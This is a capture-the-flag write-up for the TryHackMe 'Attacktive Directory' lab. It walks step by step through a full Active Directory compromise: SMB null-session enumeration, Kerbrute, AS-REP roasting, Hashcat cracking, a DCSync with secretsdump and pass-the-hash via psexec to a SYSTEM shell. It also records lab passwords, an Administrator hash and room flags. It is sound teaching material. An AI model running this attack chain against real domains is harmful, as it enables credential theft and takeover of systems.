# TryHackMe: Attacktive Directory 
## 1. Initial SMB Enumeration

### Tool: NetExec (`nxc`)

NetExec is a network service enumeration and security assessment tool. It supports protocols such as SMB, LDAP, WinRM, and SSH.

For this exercise, it was used to check whether the target allowed anonymous SMB access and to enumerate domain users.

### Command

```bash
nxc smb 10.49.175.136 -u '' -p '' --users --rid-brute
```

### Understanding the command

| Argument | Purpose |
|---|---|
| `nxc` | Executes NetExec. |
| `smb` | Specifies SMB as the protocol. |
| `10.49.175.136` | Target machine's IP address. |
| `-u ''` | Supplies an empty username. |
| `-p ''` | Supplies an empty password. |
| `--users` | Requests enumeration of domain users. |
| `--rid-brute` | Enumerates account identifiers (RIDs) to discover domain objects. |

An empty username and password attempt to establish a null or anonymous SMB session.

### Understanding RID enumeration

RID stands for Relative Identifier. In Windows, a Security Identifier (SID) identifies a security principal such as a user or group.

A domain SID is combined with an individual RID to identify a particular account.

For example:

- RID `500` is conventionally associated with the built-in Administrator account.
- RID `501` is conventionally associated with Guest.
- Other RIDs can identify ordinary domain users and groups.

By querying these identifiers, NetExec can discover accounts without already knowing their usernames.

### Observations

The enumeration was successful, and several domain accounts were discovered, including:

- `svc-admin`
- `backup`
- `a-spooks`
- `skidy`
- `james`
- `robin`
- `paradox`
- `Muirland`
- `horshark`

The output also contained account identifiers and information about domain groups.

**Why this mattered:** The discovered usernames provided a list of possible accounts to investigate through Kerberos enumeration.

The usernames were saved in a file named `users.txt` for use in the next stage.

---

## 2. Kerberos Username Enumeration

### Objective

Verify whether the usernames discovered through SMB actually existed in the Active Directory domain.

### Tool: Kerbrute

Kerbrute is a tool designed to perform enumeration and authentication-related testing against Kerberos services.

Kerberos is an authentication protocol used by Active Directory to verify the identity of users and services. It normally operates on TCP/UDP port 88.

Kerbrute can test a list of candidate usernames against a domain controller and identify valid domain accounts.

### Command

```bash
kerbrute userenum --dc 10.49.175.136 -d spookysec.local users.txt
```

### Understanding the command

| Argument | Purpose |
|---|---|
| `kerbrute` | Executes the Kerbrute tool. |
| `userenum` | Selects username enumeration mode. |
| `--dc` | Specifies the domain controller's IP address. |
| `-d` | Specifies the Active Directory domain. |
| `users.txt` | File containing candidate usernames. |

### Understanding the output

Kerbrute tests the supplied usernames against the domain controller.

A successful result identifies a username as valid within the domain.

In this assessment, Kerbrute tested 14 usernames and reported all 14 as valid domain accounts.

**Why this mattered:** We now had a verified list of domain accounts. This made it possible to investigate whether any account was configured with a Kerberos authentication weakness.

**Important:** A valid username does not mean that its password is known or that the account can be accessed.

---

## 3. AS-REP Roasting

### Objective

Identify accounts that did not require Kerberos pre-authentication.

This configuration can expose an account to an attack known as AS-REP roasting.

### Understanding Kerberos pre-authentication

In a typical Kerberos authentication process, a client must prove knowledge of its password before the Key Distribution Center (KDC) provides the requested authentication response.

This initial verification is known as pre-authentication.

However, an Active Directory account can be configured with the `Do not require Kerberos preauthentication` setting.

When this setting is enabled, an attacker may request an AS-REP response for that account without first proving knowledge of its password.

Part of the response contains data encrypted using material derived from the account's password.

If the password is weak, the captured response may be cracked offline.

### Tool: Impacket GetNPUsers

Impacket is a collection of Python classes and tools used to interact with network protocols, including SMB and Kerberos.

`GetNPUsers` is an Impacket utility specifically designed to identify accounts that do not require Kerberos pre-authentication and retrieve their AS-REP material.

### Command

```bash
impacket-GetNPUsers spookysec.local/ \
  -usersfile users.txt \
  -dc-ip 10.49.175.136 \
  -no-pass \
  -format hashcat \
  -outputfile asrep_hashes.txt
```

### Understanding the command

| Argument | Purpose |
|---|---|
| `spookysec.local/` | Specifies the target domain without providing account credentials. |
| `-usersfile users.txt` | Supplies the list of candidate usernames. |
| `-dc-ip` | Specifies the domain controller's IP address. |
| `-no-pass` | Performs the requests without supplying a password. |
| `-format hashcat` | Formats the retrieved AS-REP material for Hashcat. |
| `-outputfile` | Saves the recovered hashes to a file. |

### Understanding the output

The tool checks the supplied accounts and attempts to retrieve AS-REP responses where pre-authentication is not required.

In this assessment, an AS-REP hash was successfully obtained for:

```text
svc-admin
```

The other enumerated accounts did not return crackable AS-REP material through this check.

This indicated that `svc-admin` was configured without the Kerberos pre-authentication requirement.

**Why this mattered:** We obtained authentication material that could be tested offline without knowing the account's original password.

---

## 4. Cracking the AS-REP Hash

### Objective

Determine whether the `svc-admin` password could be recovered through offline password cracking.

### Tool: Hashcat

Hashcat is a password recovery and hash-cracking utility.

It compares candidate passwords against a captured hash or encrypted authentication response to determine whether any candidate produces a matching result.

Unlike online password guessing, offline cracking does not require repeatedly attempting to log in to the target system.

### Wordlist: RockYou

RockYou is a commonly used password wordlist in security testing.

It contains passwords collected from historical data breaches and is frequently used in password-strength assessments.

The compressed wordlist was first extracted.

```bash
sudo gzip -dk /usr/share/wordlists/rockyou.txt.gz
```

### Understanding the command

- `sudo` runs the command with elevated local permissions.
- `gzip` handles compressed files.
- `-d` decompresses the file.
- `-k` keeps the original compressed file.

The resulting wordlist was available at:

```text
/usr/share/wordlists/rockyou.txt
```

### Hashcat command

```bash
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

### Understanding the command

| Argument | Purpose |
|---|---|
| `hashcat` | Starts the password recovery tool. |
| `-m 18200` | Selects the Kerberos 5 AS-REP etype 23 hash mode. |
| `asrep_hashes.txt` | File containing the captured AS-REP hash. |
| `rockyou.txt` | Wordlist containing candidate passwords. |

### Understanding Hashcat mode 18200

Hashcat supports many different hash formats.

The `-m` argument tells Hashcat which format it should expect.

Mode `18200` corresponds to:

```text
Kerberos 5, etype 23, AS-REP
```

Selecting the correct mode is important because different authentication mechanisms use different hash formats and verification procedures.

### Observations

Hashcat successfully recovered the password. Its output reported:

```text
Status: Cracked
Recovered: 1/1
```

This means one hash was supplied and one password was successfully recovered.

### Recovered credentials

| Account | Password |
|---|---|
| `svc-admin` | `management2005` |

**Why this mattered:** We now had valid credentials that could be used to investigate the SMB shares accessible to `svc-admin`.

---

## 5. SMB Share Enumeration

### Objective

Identify which network shares were available on the target using the recovered `svc-admin` credentials.

### Tool: smbclient

`smbclient` is a command-line utility used to communicate with SMB servers.

It can list available shares, connect to a particular share, browse directories, upload files, and download files.

### Command

```bash
smbclient -L //10.49.175.136 -U 'spookysec.local/svc-admin'
```

### Understanding the command

| Argument | Purpose |
|---|---|
| `smbclient` | Starts the SMB client. |
| `-L` | Requests a list of available shares. |
| `//10.49.175.136` | Specifies the SMB server. |
| `-U` | Supplies the username for authentication. |

The command prompted for the account password:

```text
management2005
```

### Understanding the output

The target returned the following shares:

| Share | General purpose |
|---|---|
| `ADMIN$` | Administrative share associated with the Windows directory. |
| `backup` | A named share used for backup-related files. |
| `C$` | Administrative share for the C: drive. |
| `IPC$` | Used for inter-process communication and certain network operations. |
| `NETLOGON` | Commonly used for domain logon scripts and related files. |
| `SYSVOL` | Stores domain-wide public files, including Group Policy data. |

The `backup` share was particularly interesting because of its name and potential relevance to domain credentials.

**Why this mattered:** The account had access to a share that could contain useful information. The next step was to inspect it.

---

## 6. Retrieving and Decoding the Backup Credentials

### Objective

Access the `backup` SMB share and identify whether it contained useful files.

### Command

```bash
smbclient //10.49.175.136/backup -U 'spookysec.local/svc-admin'
```

Enter the password when prompted:

```text
management2005
```

After successful authentication, an SMB interactive prompt appears.

The following commands were executed inside that prompt:

```text
ls
get backup_credentials.txt
exit
```

### Understanding the commands

| Command | Purpose |
|---|---|
| `ls` | Lists the files and directories inside the connected share. |
| `get` | Downloads a file from the SMB share to the local machine. |
| `exit` | Closes the SMB session. |

The `ls` command revealed:

```text
backup_credentials.txt
```

The file was downloaded to the Kali machine.

### Understanding Base64 encoding

The downloaded file contained Base64-encoded information.

Base64 is an encoding scheme that represents binary or textual data using a restricted set of printable characters.

It is frequently used to represent data in a format that can be transmitted or stored as text.

However, Base64 is not encryption. It does not provide confidentiality or password protection. Anyone with the encoded content can decode it.

### Decoding the file

```bash
base64 -d backup_credentials.txt
```

### Understanding the command

- `base64` runs the Base64 encoding and decoding utility.
- `-d` instructs it to decode the supplied content.
- `backup_credentials.txt` is the downloaded file.

### Observations

The decoded output revealed another set of domain credentials:

```text
backup@spookysec.local:backup2517860
```

### Recovered credentials

| Account | Password |
|---|---|
| `backup@spookysec.local` | `backup2517860` |

**Why this mattered:** We discovered another domain account. Its privileges had not yet been established, so the next step was to investigate what access it possessed.

---

## 7. Extracting Domain Credential Data

### Objective

Use the recovered `backup` credentials to investigate whether the account had privileges to retrieve domain credential information.

### Tool: Impacket secretsdump

`secretsdump` is an Impacket utility used to extract credential-related information from Windows systems.

Depending on the access available and the options supplied, it can retrieve information such as password hashes, Kerberos keys, and other security data.

For Active Directory environments, it can use the Directory Replication Service Remote Protocol (DRSUAPI) to request directory replication data.

An account with sufficient directory replication permissions may abuse this functionality to perform a DCSync operation.

### Understanding DCSync

DCSync is a technique that uses Active Directory replication functionality to request password-related data from a domain controller.

Under normal circumstances, directory replication is used by domain controllers to synchronize directory information.

However, accounts with certain replication permissions can request this data even if they are not themselves domain controllers.

This makes excessive replication privileges a significant security risk.

### Command

```bash
impacket-secretsdump -just-dc \
  'spookysec.local/backup:backup2517860'@10.49.175.136
```

### Understanding the command

| Argument | Purpose |
|---|---|
| `impacket-secretsdump` | Starts Impacket's credential extraction utility. |
| `-just-dc` | Requests domain controller credential data rather than performing a broader extraction. |
| `spookysec.local` | Specifies the Active Directory domain. |
| `backup` | Specifies the account used for authentication. |
| `backup2517860` | Supplies the recovered account password. |
| `10.49.175.136` | Specifies the target domain controller. |

### Understanding the output

The tool successfully connected using the DRSUAPI method and returned credential information for domain accounts.

One particularly important entry was the built-in Administrator account.

The output contained an entry in the following general format:

```text
username:RID:LM_hash:NT_hash:::
```

For the Administrator account, the relevant values were:

```text
Administrator
RID: 500
NTLM hash: 0e0363213e37b94221497260b0bcb4fc
```

The LM hash field contained:

```text
aad3b435b51404eeaad3b435b51404ee
```

### Understanding the hash fields

| Field | Meaning |
|---|---|
| Username | Name of the domain account. |
| RID | Relative Identifier of the account. |
| LM hash | Legacy LAN Manager hash field. |
| NT hash | NTLM password hash used in Windows authentication. |

The RID `500` identifies the built-in Administrator account.

The LM value shown is a commonly encountered placeholder representing an empty or disabled LM hash.

The NT hash is not the plaintext password. It is a hash representation that can be used in certain authentication scenarios.

### Observation

The successful extraction demonstrated that the `backup` account had sufficient directory replication privileges to retrieve domain credential data.

**Why this mattered:** We obtained the Administrator NTLM hash, which provided an opportunity to authenticate without recovering the plaintext Administrator password.

---

## 8. Pass-the-Hash with Impacket PsExec

### Objective

Use the Administrator NTLM hash obtained in the previous stage to attempt authentication to the target without knowing the plaintext password.

### Understanding Pass-the-Hash

Pass-the-Hash is an authentication technique in which an attacker uses an NTLM password hash instead of the original plaintext password.

In environments where NTLM authentication is accepted, the hash can be used as authentication material.

This is particularly significant because obtaining a password hash may be sufficient to gain access even when the original password is unknown.

### Tool: Impacket PsExec

Impacket's PsExec implementation allows a user to execute commands remotely on a Windows system through SMB.

It can use an administrative SMB connection to upload an executable, create a Windows service, and start that service to establish a remote command shell.

### Command

```bash
impacket-psexec -hashes \
  'aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc' \
  'spookysec.local/Administrator@10.49.175.136'
```

### Understanding the command

| Argument | Purpose |
|---|---|
| `impacket-psexec` | Starts the remote execution utility. |
| `-hashes` | Specifies NTLM hash-based authentication. |
| First hash value | LM hash field. |
| Second hash value | NT hash field. |
| `spookysec.local` | Specifies the domain. |
| `Administrator` | Specifies the account being used. |
| `10.49.175.136` | Specifies the target machine. |

The hash values are supplied in the format:

```text
LM_HASH:NT_HASH
```

### Understanding the output

The tool returned several important messages:

```text
[*] Requesting shares on 10.49.175.136.....
[*] Found writable share ADMIN$
[*] Uploading file ...
[*] Opening SVCManager on 10.49.175.136.....
[*] Creating service ... on 10.49.175.136.....
[*] Starting service ...
```

These messages indicate the following:

1. **Requesting shares:** PsExec attempted to establish an SMB connection and identify accessible shares.
2. **Writable ADMIN$ share:** The account had the required access to the administrative share.
3. **Uploading file:** PsExec uploaded its service executable to the target.
4. **Opening SVCManager:** It connected to the Windows Service Control Manager.
5. **Creating service:** A temporary Windows service was created.
6. **Starting service:** The service was started to establish remote command execution.

The tool then opened a Windows command shell:

```text
Microsoft Windows [Version 10.0.17763.1490]
```

This confirmed that remote command execution had been established.

---

## 9. Confirming the Access Level

### Objective

Verify the identity and privilege level of the current remote Windows session.

### Command 1: whoami

```cmd
whoami
```

**Purpose:** Displays the identity under which the current process is running.

Output:

```text
nt authority\system
```

`NT AUTHORITY\SYSTEM` is a highly privileged local Windows security principal. It has extensive privileges on the local machine and is generally more powerful than an ordinary user account.

### Command 2: hostname

```cmd
hostname
```

**Purpose:** Displays the computer's hostname.

Output:

```text
AttacktiveDirectory
```

This confirmed that the remote shell was running on the intended target machine.

### Observation

The results confirmed:

- Remote command execution was successful.
- The session was running as `NT AUTHORITY\SYSTEM`.
- The compromised machine was `AttacktiveDirectory`.

**Result:** SYSTEM-level access to the target Domain Controller was successfully obtained.

---

## 10. Beginning Flag Discovery

### Objective

Inspect the Windows user directories and identify files relevant to the TryHackMe room.

### Understanding the Windows command shell

The remote shell opened by PsExec was a Windows Command Prompt (CMD), not a Linux terminal.

This distinction is important because commands available in Kali Linux are not necessarily available in Windows CMD.

For example:

| Linux command | Windows CMD equivalent |
|---|---|
| `ls` | `dir` |
| `cat` | `type` |
| `pwd` | `cd` |
| `clear` | `cls` |

An attempt to execute `ls` returned:

```text
'ls' is not recognized as an internal or external command
```

This happened because `ls` is not a standard Windows CMD command.

The equivalent command is `dir`.

### Listing user profiles

Command:

```cmd
dir C:\Users
```

**Purpose:** Lists the directories and files inside the Windows user-profile folder.

The output included:

- `a-spooks`
- `Administrator`
- `backup`
- `backup.THM-AD`
- `Public`
- `svc-admin`

Each directory represents a user profile or system-provided profile directory.

### Inspecting the a-spooks Desktop

Command:

```cmd
dir C:\Users\a-spooks\Desktop
```

**Purpose:** Lists the contents of the Desktop directory belonging to the `a-spooks` account.

The output showed:

```text
0 File(s) 0 bytes
```

This indicated that the directory did not contain any files.

### Inspecting the backup Desktop

Command:

```cmd
dir C:\Users\backup\Desktop
```

The output revealed:

```text
PrivEsc.txt
```

The directory listing showed:

```text
1 File(s) 26 bytes
```

This confirmed that a file named `PrivEsc.txt` existed in the backup account's Desktop directory.

### Reading the file

An initial attempt was made to read the file from the wrong directory:

```cmd
type C:\Users\a-spooks\Desktop\PrivEsc.txt
```

Windows returned:

```text
The system cannot find the file specified.
```

The error occurred because the file was not located in the `a-spooks` Desktop.

The correct command was:

```cmd
type C:\Users\backup\Desktop\PrivEsc.txt
```

The `type` command displays the contents of a text file in Windows CMD.

The output was:

```text
TryHackMe{B4ckM3UpSc0tty!}
```

This was the flag found in the `backup` user's Desktop.

---

## 11. Retrieving the backup User Flag

The `PrivEsc.txt` file contained the first flag discovered during the Windows user-directory inspection.

### Command

```cmd
type C:\Users\backup\Desktop\PrivEsc.txt
```

### Output

```text
TryHackMe{B4ckM3UpSc0tty!}
```

### Understanding the result

- `type` displays the contents of the specified text file.
- The file was located inside the `backup` user's Desktop directory.
- The remote session had sufficient privileges to read the file.
- The output provided the flag associated with this stage.

**Flag:**

```text
TryHackMe{B4ckM3UpSc0tty!}
```

---

## 12. Retrieving the Administrator Flag

After retrieving the backup flag, I moved on to the Administrator user's Desktop.

I inspected the Administrator Desktop and retrieved the flag stored there.

### Flag

```text
TryHackMe{4ctiveD1rectoryM4st3r}
```

### Understanding the result

The Administrator flag was successfully retrieved from the target while using the remote Windows command shell.

The session was running as:

```text
NT AUTHORITY\SYSTEM
```

This privilege level allowed access to files belonging to other local user profiles.

**Why this mattered:** This confirmed that the elevated access obtained through the Administrator NTLM hash could be used to access protected user directories and retrieve their contents.

---

## 13. Locating the svc-admin User Flag

After retrieving the backup and Administrator flags, I moved on to the `svc-admin` user's Desktop.

I initially attempted to access the folder using the `type` command. However, `type` is used to display file contents rather than list directory contents.

I used the `dir` command instead.

### Command

```cmd
dir C:\Users\svc-admin\Desktop
```

### Output

```text
Volume Serial Number is EEA6-70E8

Directory of C:\Users\svc-admin\Desktop

04/04/2020  11:18 AM    <DIR>          .
04/04/2020  11:18 AM    <DIR>          ..
04/04/2020  11:18 AM                28 user.txt.txt
               1 File(s)             28 bytes
               2 Dir(s)  18,159,312,896 bytes free
```

### Understanding the output

- `dir` lists the files and folders inside the specified directory.
- The output revealed a file named `user.txt.txt`.
- The file is 28 bytes in size.
- The double `.txt` extension must be included when accessing the file.

### Retrieving the file contents

To read the contents of the file, use the Windows CMD `type` command:

```cmd
type C:\Users\svc-admin\Desktop\user.txt.txt
```

The `type` command displays the contents of a text file directly in the terminal.

**Status:** The `user.txt.txt` file has been located. Its contents and flag should be recorded after executing the command.

**Why this mattered:** This identified the next flag file and established its exact location within the `svc-admin` user profile.
